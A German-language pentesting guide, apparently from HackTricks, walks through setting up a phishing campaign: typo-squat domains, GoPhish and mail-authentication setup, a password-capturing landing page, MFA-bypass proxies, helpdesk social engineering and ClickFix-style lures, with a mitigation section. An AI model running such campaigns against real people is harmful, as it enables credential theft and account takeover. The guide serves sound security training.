# <span class="translation-source-anchor" id="phishing-methodology"></span>Phishing-Methodik

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Methodik

1. Das Opfer auskundschaften
   1. Die **Opferdomain** auswählen.
   2. Eine grundlegende Web-Recherche durchführen, um **nach Anmeldeportalen zu suchen** , die das Opfer verwendet, und **entscheiden** , welches davon Sie **nachahmen** werden.
   3. Mithilfe von **OSINT** **E-Mail-Adressen finden**.
2. Die Umgebung vorbereiten
   1. Die **Domain kaufen** , die Sie für die Phishing-Bewertung verwenden werden
   2. Die zugehörigen Einträge des E-Mail-Dienstes **konfigurieren** (SPF, DMARC, DKIM, rDNS)
   3. Den VPS mit **gophish** konfigurieren
3. Die Kampagne vorbereiten
   1. Die **E-Mail-Vorlage** vorbereiten
   2. Die **Webseite** zum Stehlen der Zugangsdaten vorbereiten
4. Die Kampagne starten!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Ähnliche Domainnamen generieren oder eine vertrauenswürdige Domain kaufen

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Techniken zur Variation von Domainnamen

- **Schlüsselwort**: Der Domainname **enthält** ein wichtiges **Schlüsselwort** der ursprünglichen Domain (z. B. zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Bindestrich in Subdomain**: Den **Punkt einer Subdomain durch einen Bindestrich ersetzen** (z. B. www-zelster.com).
- **Neue TLD**: Dieselbe Domain mit einer **neuen TLD** verwenden (z. B. zelster.org)
- **Homoglyph**: Einen Buchstaben im Domainnamen durch **ähnlich aussehende Buchstaben** **ersetzen** (z. B. zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Buchstabendreher:** Zwei Buchstaben im Domainnamen **vertauschen** (z. B. zelsetr.com).
- **Singularisierung/Pluralisierung**: Am Ende des Domainnamens ein „s“ hinzufügen oder entfernen (z. B. zeltsers.com).
- **Auslassung**: Einen der Buchstaben im Domainnamen **entfernen** (z. B. zelser.com).
- **Wiederholung:** Einen der Buchstaben im Domainnamen **wiederholen** (z. B. zeltsser.com).
- **Ersetzung**: Wie Homoglyphen, aber weniger unauffällig. Dabei wird ein Buchstabe im Domainnamen ersetzt, möglicherweise durch einen Buchstaben in unmittelbarer Nähe des ursprünglichen Buchstabens auf der Tastatur (z. B. zektser.com).
- **Subdomainbildung**: Füge einen **Punkt** in den Domainnamen ein (z. B. ze.lster.com).
- **Einfügung**: Dabei wird ein Buchstabe in den Domainnamen **eingefügt** (z. B. zerltser.com).
- **Fehlender Punkt**: Hänge die TLD an den Domainnamen an (z. B. zelstercom.com).

**Automatische Tools**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Websites**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Bit-Manipulation

Es besteht die **Möglichkeit, dass gespeicherte oder übertragene Bits aufgrund verschiedener Faktoren wie Sonneneruptionen, kosmischer Strahlung oder Hardwarefehler automatisch umkippen** .

Wird dieses Konzept **auf DNS-Anfragen angewendet**, kann es vorkommen, dass die **beim DNS-Server eingehende Domain** nicht mit der ursprünglich angefragten Domain übereinstimmt.

Beispielsweise kann eine Änderung eines einzelnen Bits die Domain „windows.com“ in „windnws.com“ ändern.

Angreifer können sich dies zunutze machen, indem sie **mehrere Domains registrieren, die durch Bitflipping entstanden sind und der Domain des Opfers ähneln** . Sie beabsichtigen damit, legitime Nutzer auf ihre eigene Infrastruktur umzuleiten.

Weitere Informationen findest du unter [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Eine vertrauenswürdige Domain kaufen

Du kannst unter [https://www.expireddomains.net/](https://www.expireddomains.net) nach einer abgelaufenen Domain suchen, die du verwenden könntest.\
Um sicherzustellen, dass die abgelaufene Domain, die du kaufen möchtest, **bereits ein gutes SEO-Ranking hat** , kannst du nachsehen, wie sie kategorisiert ist in:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>E-Mail-Adressen ermitteln

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (100 % kostenlos)
- [https://phonebook.cz/](https://phonebook.cz) (100 % kostenlos)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Um gültige E-Mail-Adressen **in größerer Zahl zu entdecken** oder **die bereits entdeckten Adressen zu überprüfen** , kannst du prüfen, ob du sie über die SMTP-Server des Opfers per Brute-Force ermitteln kannst. [Hier erfährst du, wie du E-Mail-Adressen überprüfen/ermitteln kannst](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Denk außerdem daran: Wenn die Nutzer **ein Webportal für den Zugriff auf ihre E-Mails verwenden**, kannst du prüfen, ob es für **Brute-Force-Angriffe auf Benutzernamen** anfällig ist, und die Schwachstelle gegebenenfalls ausnutzen.

## <span class="translation-source-anchor" id="configuring-gophish"></span>GoPhish konfigurieren

### Installation

Sie können es von [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0) herunterladen

Laden Sie es herunter, entpacken Sie es in `/opt/gophish` und führen Sie `/opt/gophish/gophish`\
 aus. In der Ausgabe wird Ihnen ein Passwort für den Admin-Benutzer auf Port 3333 angezeigt. Rufen Sie daher diesen Port auf und verwenden Sie diese Anmeldedaten, um das Admin-Passwort zu ändern. Möglicherweise müssen Sie diesen Port lokal tunneln:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Konfiguration

**TLS-Zertifikat konfigurieren**

Vor diesem Schritt sollten Sie die **Domain, die Sie verwenden möchten, bereits gekauft haben** . Sie muss auf die **IP-Adresse** des VPS **zeigen** , auf dem Sie **gophish** konfigurieren.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**E-Mail konfigurieren**

Beginnen Sie mit der Installation: `apt-get install postfix`

Fügen Sie anschließend die Domain zu den folgenden Dateien hinzu:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Ändern Sie außerdem diese Variablen in `/etc/postfix/main.cf`:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Ändern Sie abschließend die Dateien **`/etc/hostname`** und **`/etc/mailname`** so, dass sie Ihren Domainnamen enthalten, und **starten Sie Ihren VPS neu.**

Erstellen Sie nun einen **DNS-A-Record** für `mail.<domain>`, der auf die **IP-Adresse** des VPS zeigt, sowie einen **DNS-MX-Record** , der auf `mail.<domain>` zeigt.

Testen wir nun den Versand einer E-Mail:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Gophish konfigurieren**

Beenden Sie gophish und konfigurieren wir es.\
Ändern Sie `/opt/gophish/config.json` wie folgt (beachten Sie die Verwendung von HTTPS):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Gophish-Dienst konfigurieren**

Um den gophish-Dienst zu erstellen, damit er automatisch gestartet und als Dienst verwaltet werden kann, können Sie die Datei `/etc/init.d/gophish` mit folgendem Inhalt erstellen:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Schließen Sie die Konfiguration des Dienstes ab und überprüfen Sie ihn mit folgendem Befehl:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Mailserver und Domain konfigurieren

### <span class="translation-source-anchor" id="wait--be-legit"></span>Warten und seriös bleiben

Je älter eine Domain ist, desto geringer ist die Wahrscheinlichkeit, dass sie als Spam erkannt wird. Daher sollten Sie vor dem Phishing-Test so lange wie möglich warten (mindestens eine Woche). Außerdem verbessert sich der Ruf, wenn Sie eine Seite zu einem angesehenen Bereich erstellen.

Beachten Sie, dass Sie zwar eine Woche warten müssen, aber alles bereits jetzt fertig konfigurieren können.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Reverse-DNS-Eintrag (rDNS) konfigurieren

Richten Sie einen rDNS-Eintrag (PTR) ein, der die IP-Adresse des VPS in den Domainnamen auflöst.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Sender Policy Framework (SPF)-Eintrag

Du musst **einen SPF-Eintrag für die neue Domain konfigurieren**. Wenn du nicht weißt, was ein SPF-Eintrag ist, [**lies diese Seite**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Du kannst [https://www.spfwizard.net/](https://www.spfwizard.net) verwenden, um deine SPF-Richtlinie zu erstellen (verwende die IP-Adresse des VPS-Servers).

![SPF-Wizard-Formular zum Erstellen eines SPF-Eintrags für eine Phishing-Domain](<../../images/image (1037).png>)

Dies ist der Inhalt, der in einem TXT-Eintrag der Domain festgelegt werden muss:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>DMARC-Eintrag (Domain-based Message Authentication, Reporting & Conformance)

Du musst **einen DMARC-Eintrag für die neue Domain konfigurieren**. Wenn du nicht weißt, was ein DMARC-Eintrag ist, [**lies diese Seite**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Du musst einen neuen DNS-TXT-Eintrag mit dem Hostnamen `_dmarc.<domain>` und folgendem Inhalt erstellen:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>DomainKeys-identifizierte E-Mail (DKIM)

Du musst **DKIM für die neue Domain konfigurieren**. Wenn du nicht weißt, was ein DKIM-Eintrag ist, [**lies diese Seite**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Dieses Tutorial basiert auf: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Du musst beide B64-Werte, die der DKIM-Schlüssel erzeugt, zusammenfügen:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Teste die Bewertung deiner E-Mail-Konfiguration

Das kannst du mit [https://www.mail-tester.com/](https://www.mail-tester.com)\
 tun. Rufe einfach die Seite auf und sende eine E-Mail an die dort angegebene Adresse:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Du kannst deine E-Mail-Konfiguration auch **überprüfen** , indem du eine E-Mail an `check-auth@verifier.port25.com` sendest und **die Antwort ausliest** (dazu musst du Port **25** **öffnen** und die Antwort in der Datei _/var/mail/root_ einsehen, wenn du die E-Mail als Root-Benutzer sendest).\
Vergewissere dich, dass alle Tests bestanden werden:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Du könntest auch eine **Nachricht an ein Gmail-Konto senden, über das du verfügst**, und die **E-Mail-Header** in deinem Gmail-Posteingang überprüfen. `dkim=pass` sollte im Headerfeld `Authentication-Results` vorhanden sein.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>​Aus der Spamhouse-Blacklist entfernen

Die Seite [www.mail-tester.com](https://www.mail-tester.com) kann dir anzeigen, ob deine Domain von Spamhouse blockiert wird. Du kannst die Entfernung deiner Domain/IP-Adresse beantragen unter: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Aus der Microsoft-Blacklist entfernen

​​Du kannst die Entfernung deiner Domain/IP-Adresse unter [https://sender.office.com/](https://sender.office.com) beantragen.

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>GoPhish-Kampagne erstellen und starten

### <span class="translation-source-anchor" id="sending-profile"></span>Versandprofil

- Lege einen **Namen zur Identifizierung** des Absenderprofils fest
- Entscheide, über welches Konto du die Phishing-E-Mails versenden möchtest. Vorschläge: _noreply, support, servicedesk, salesforce..._
- Sie können Benutzername und Passwort leer lassen, müssen aber unbedingt „Ignore Certificate Errors“ aktivieren.

![GoPhish-Kampagne erstellen und starten – Versandprofil: Sie können Benutzername und Passwort leer lassen, müssen aber unbedingt „Ignore Certificate Errors“ aktivieren](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Es wird empfohlen, die Funktion „**Test-E-Mail senden**“ zu verwenden, um zu überprüfen, ob alles funktioniert.\
> Ich würde empfehlen, **die Test-E-Mails an 10-Minuten-Mail-Adressen zu senden** , damit Ihre Tests nicht zu einer Sperrung führen.

### <span class="translation-source-anchor" id="email-template"></span>E-Mail-Vorlage

- Legen Sie einen **Namen zur Identifizierung** der Vorlage fest.
- Geben Sie dann einen **Betreff** ein (nichts Ungewöhnliches, sondern etwas, das Sie in einer normalen E-Mail erwarten würden).
- Achten Sie darauf, dass „**Tracking-Bild hinzufügen**“ aktiviert ist.
- Verfassen Sie die **E-Mail-Vorlage** (Sie können Variablen wie im folgenden Beispiel verwenden):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Beachten Sie, dass es **zur Erhöhung der Glaubwürdigkeit der E-Mail** empfehlenswert ist, eine Signatur aus einer E-Mail des Kunden zu verwenden. Vorschläge:

- Senden Sie eine E-Mail an eine **nicht existierende Adresse** und prüfen Sie, ob die Antwort eine Signatur enthält.
- Suchen Sie nach **öffentlichen E-Mail-Adressen** wie info@ex.com, press@ex.com oder public@ex.com, senden Sie ihnen eine E-Mail und warten Sie auf die Antwort.
- Versuchen Sie, eine **gültige, entdeckte** E-Mail-Adresse zu kontaktieren, und warten Sie auf die Antwort.

![Versandprofil – E-Mail-Vorlage: Versuchen Sie, eine gültige, entdeckte E-Mail-Adresse zu kontaktieren, und warten Sie auf die Antwort](<../../images/image (80).png>)

> [!TIP]
> Mit der E-Mail-Vorlage können Sie auch **Dateien zum Versand anhängen**. Wenn Sie außerdem NTLM-Challenges mithilfe speziell präparierter Dateien/Dokumente abgreifen möchten, [lesen Sie diese Seite](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Landingpage

- Geben Sie einen **Namen** ein.
- **Schreiben Sie den HTML-Code** der Webseite. Beachten Sie, dass Sie Webseiten **importieren** können.
- Aktivieren Sie **Übermittelte Daten erfassen** und **Passwörter erfassen**.
- Legen Sie eine **Weiterleitung** fest.

![E-Mail-Vorlage – Landingpage: Aktivieren Sie „Übermittelte Daten erfassen“ und „Passwörter erfassen“](<../../images/image (826).png>)

> [!TIP]
> Normalerweise müssen Sie den HTML-Code der Seite ändern und lokal einige Tests durchführen (vielleicht mit einem Apache-Server), **bis Ihnen das Ergebnis gefällt.** Schreiben Sie dann diesen HTML-Code in das Feld.\
> Beachten Sie, dass Sie **statische Ressourcen verwenden** müssen, falls die HTML-Seite beispielsweise CSS- und JS-Dateien benötigt. Diese können Sie unter _**/opt/gophish/static/endpoint**_ speichern und anschließend über _**/static/\<filename>**_ darauf zugreifen

> [!TIP]
> Für die Weiterleitung könnten Sie **Benutzer auf die legitime Hauptwebseite** des Opfers weiterleiten oder sie beispielsweise zu _/static/migration.html_ umleiten, einen **Ladekreis (**[**https://loading.io/**](https://loading.io)**) für 5 Sekunden anzeigen und dann angeben, dass der Vorgang erfolgreich war**.

### <span class="translation-source-anchor" id="users--groups"></span>Benutzer & Gruppen

- Namen festlegen
- **Die Daten importieren** (beachten Sie, dass Sie für die Verwendung der Vorlage für das Beispiel den Vornamen, Nachnamen und die E-Mail-Adresse jedes Benutzers benötigen)

![Landingpage – Benutzer & Gruppen: Die Daten importieren (beachten Sie, dass Sie für die Verwendung der Vorlage für das Beispiel den Vornamen, Nachnamen und die E-Mail-Adresse jedes Benutzers benötigen)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Kampagne

Erstellen Sie abschließend eine Kampagne, indem Sie einen Namen, die E-Mail-Vorlage, die Landingpage, die URL, das Versandprofil und die Gruppe auswählen. Beachten Sie, dass die URL der Link ist, der an die Opfer gesendet wird.

Beachten Sie, dass das **Versandprofil das Senden einer Test-E-Mail ermöglicht, damit Sie sehen können, wie die endgültige Phishing-E-Mail aussieht**:

![Benutzer & Gruppen – Kampagne: Beachten Sie, dass das Versandprofil das Senden einer Test-E-Mail ermöglicht, damit Sie sehen können, wie die endgültige Phishing-E-Mail aussieht](<../../images/image (192).png>)

Sobald alles bereit ist, starten Sie einfach die Kampagne!

## <span class="translation-source-anchor" id="website-cloning"></span>Website-Klonen

Wenn Sie die Website aus irgendeinem Grund klonen möchten, sehen Sie sich die folgende Seite an:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>C2-gesteuerter Köder zur Zertifikatsreparatur auf einer kompromittierten Website

Eingeschleustes JavaScript auf einer legitimen Website kann den Watering-Hole-Köder auf Windows-Besucher und den vorgesehenen Host beschränken und anschließend einen Operator-Endpunkt abfragen, bevor es die Seite ersetzt. Bei einem beobachteten Ablauf `GET /image-check?t=<datetime>` konnte der Server Besucher anhand ihrer IP-Adresse und Geolokalisierung auswählen: **HTTP 200 ließ die echte Seite bestehen**, während bei ausbleibender Antwort eine lokalisierte gefälschte Chrome-Zertifikatswarnung an ihre Stelle trat. Dies ist ein clientseitiger Seitenaustausch und kein TLS-Fehler des Browsers; der Köder wird im Zweig mit nicht verfügbarem C2 angezeigt, sodass eine fehlgeschlagene Prüfung die Seite nicht unverändert lässt.<sup>[[16]](#references)</sup>

Die Schaltfläche **Zertifikat installieren** in der Warnung sendete `POST /report-url` mit JSON, das `window.location.href` enthielt, und startete einen MSI-Download. Das Installationsprogramm musste weiterhin vom Benutzer ausgeführt werden. Nach der Ausführung sendete die Hintertür `/register-ip`; bei späteren Besuchen dieses Hosts konnte der Server dann mit der Antwort für die normale Seite reagieren. Die drei Anfragen unterscheiden zwischen Besucherauswahl, Klick und Ausführung; ein Download allein beweist nicht, dass das Installationsprogramm ausgeführt wurde.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Mit Backdoors versehene Dokumente und Dateien

Bei manchen Phishing-Tests (vor allem bei Red Teams) möchten Sie möglicherweise auch **Dateien mit einer Art Backdoor versenden** (vielleicht eine C2 oder einfach etwas, das eine Authentifizierung auslöst).\
Auf der folgenden Seite finden Sie einige Beispiele:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>MFA-Phishing

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Über einen MitM-Proxy

Der vorherige Angriff ist ziemlich raffiniert, da Sie eine echte Website vortäuschen und die vom Benutzer eingegebenen Informationen erfassen. Wenn der Benutzer jedoch nicht das richtige Passwort eingegeben hat oder die gefälschte Anwendung mit 2FA konfiguriert ist, **ermöglichen Ihnen diese Informationen nicht, sich als der getäuschte Benutzer auszugeben**.

Hier sind Tools wie [**evilginx2**](https://github.com/kgretzky/evilginx2), [**CredSniper**](https://github.com/ustayready/CredSniper) und [**muraena**](https://github.com/muraenateam/muraena) nützlich. Mit diesem Tool können Sie einen MitM-ähnlichen Angriff durchführen. Im Wesentlichen funktioniert der Angriff folgendermaßen:

1. Sie **täuschen das Anmeldeformular** der echten Webseite nach.
2. Der Benutzer **sendet** seine **Anmeldedaten** an Ihre gefälschte Seite. Das Tool sendet diese an die echte Webseite weiter und **prüft, ob die Anmeldedaten gültig sind**.
3. Wenn das Konto mit **2FA** konfiguriert ist, fordert die MitM-Seite diese an. Sobald der **Benutzer sie eingibt** , sendet das Tool sie an die echte Webseite weiter.
4. Sobald der Benutzer authentifiziert ist, haben Sie als Angreifer **die Anmeldedaten, die 2FA, das Cookie und sämtliche Informationen** aus jeder Interaktion erfasst, während das Tool einen MitM-Angriff ausführt.

### <span class="translation-source-anchor" id="via-vnc"></span>Über VNC

Was wäre, wenn du das Opfer nicht auf eine **Schadseite mit demselben Erscheinungsbild wie die Originalseite** leitest, sondern zu einer **VNC-Sitzung mit einem Browser, der mit der echten Webseite verbunden ist**? Du kannst sehen, was es tut, das Passwort, die verwendete MFA und die Cookies stehlen …\
Das ist mit [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC) möglich.<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Die Erkennung der Erkennung

Eine der besten Möglichkeiten, um herauszufinden, ob du aufgeflogen bist, ist natürlich, **deine Domain in Sperrlisten zu suchen**. Wenn sie dort aufgeführt ist, wurde deine Domain irgendwie als verdächtig eingestuft.\
Eine einfache Möglichkeit, zu prüfen, ob deine Domain in einer Sperrliste auftaucht, ist die Verwendung von [https://malwareworld.com/](https://malwareworld.com)

Es gibt jedoch andere Möglichkeiten, herauszufinden, ob das Opfer **aktiv nach verdächtigen Phishing-Aktivitäten in freier Wildbahn sucht** , wie hier erklärt:


{{#ref}}
detecting-phising.md
{{#endref}}

Du kannst **eine Domain mit einem sehr ähnlichen Namen** wie die Domain des Opfers **kaufen und/oder ein Zertifikat** für eine **Subdomain** einer von dir kontrollierten Domain **generieren, die** das **Stichwort** aus der Domain des Opfers enthält. Wenn das **Opfer** irgendeine Art von **DNS- oder HTTP-Interaktion** mit ihnen durchführt, weißt du, dass **es aktiv nach verdächtigen Domains sucht** , und musst sehr unauffällig vorgehen.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Phishing bewerten

Verwende [**Phishious** ](https://github.com/Rices/Phishious), um zu prüfen, ob deine E-Mail im Spam-Ordner landet, blockiert wird oder erfolgreich ist.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Kompromittierung von Identitäten mit persönlicher Betreuung (MFA-Zurücksetzung durch den Helpdesk)

Moderne Angreifergruppen überspringen zunehmend E-Mail-Köder vollständig und **zielen direkt auf die Abläufe des Service Desks bzw. der Identitätswiederherstellung** , um MFA zu umgehen.  Der Angriff besteht vollständig aus „Living off the Land“: Sobald der Angreifer über gültige Anmeldedaten verfügt, bewegt er sich mit integrierten Administrationswerkzeugen weiter – Malware ist nicht erforderlich.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Angriffsablauf
1. Das Opfer auskundschaften 
   * Persönliche und geschäftliche Informationen aus LinkedIn, Datenlecks, öffentlichen GitHub-Repositories usw. zusammentragen.  
   * Wichtige Identitäten (Führungskräfte, IT, Finanzabteilung) ermitteln und den **genauen Helpdesk-Prozess** für das Zurücksetzen von Passwörtern bzw. MFA erfassen.
2. Social Engineering in Echtzeit  
   * Den Helpdesk telefonisch, über Teams oder per Chat kontaktieren und sich als Zielperson ausgeben (oft mit **gefälschter Anrufer-ID** oder **geklonter Stimme**).  
   * Die zuvor gesammelten personenbezogenen Daten angeben, um die wissensbasierte Verifizierung zu bestehen.  
   * Den Mitarbeiter dazu bringen, **das MFA-Geheimnis zurückzusetzen** oder einen **SIM-Swap** für eine registrierte Mobilfunknummer durchzuführen.
3. Unmittelbare Aktionen nach dem Zugriff (in realen Fällen innerhalb von ≤60 Minuten)  
   * Über ein beliebiges Web-SSO-Portal einen ersten Zugangspunkt schaffen.  
   * AD / AzureAD mit integrierten Tools aufzählen (keine Binärdateien werden abgelegt):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Seitliche Bewegung mit **WMI**, **PsExec** oder legitimen **RMM** -Agenten, die in der Umgebung bereits auf der Zulassungsliste stehen.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Erkennung und Abwehr
* Behandeln Sie die Identitätswiederherstellung durch den Helpdesk als **privilegierten Vorgang** – verlangen Sie eine verstärkte Authentifizierung und die Genehmigung durch eine Führungskraft.
* Implementieren Sie Regeln für **Identity Threat Detection & Response (ITDR)** / **UEBA** , die folgende Ereignisse melden:  
  * Änderung der MFA-Methode + Authentifizierung von einem neuen Gerät / aus einer neuen geografischen Region.  
  * Unmittelbare Rechteausweitung für denselben Principal (Benutzer → Administrator).  
* Zeichnen Sie Helpdesk-Anrufe auf und verlangen Sie vor jeder Zurücksetzung einen **Rückruf unter einer bereits registrierten Nummer** .
* Implementieren Sie **Just-in-Time-Zugriff (JIT) / privilegierten Zugriff** , damit kürzlich zurückgesetzte Konten **nicht** automatisch Tokens mit hohen Berechtigungen erben.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Täuschung in großem Maßstab – SEO-Manipulation und „ClickFix“-Kampagnen
Massenangriffe dienen Commodity-Gruppen dazu, die Kosten aufwendiger Operationen auszugleichen, indem sie **Suchmaschinen und Werbenetzwerke zum Verbreitungsweg machen**.<sup>[[6]](#references)</sup>

1. **SEO-Manipulation / Malvertising** platziert ein gefälschtes Ergebnis wie `chromium-update[.]site` ganz oben in den Suchanzeigen.
2. Das Opfer lädt einen kleinen **Loader der ersten Stufe** herunter (häufig JS/HTA/ISO). Beispiele, die Unit 42 beobachtet hat:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. Der Loader exfiltriert Browser-Cookies und Anmeldedatenbanken und lädt dann einen **unauffälligen Loader** nach, der *in Echtzeit* entscheidet, ob Folgendes installiert wird:
   * RAT (z. B. AsyncRAT, RustDesk)
   * Ransomware / Wiper
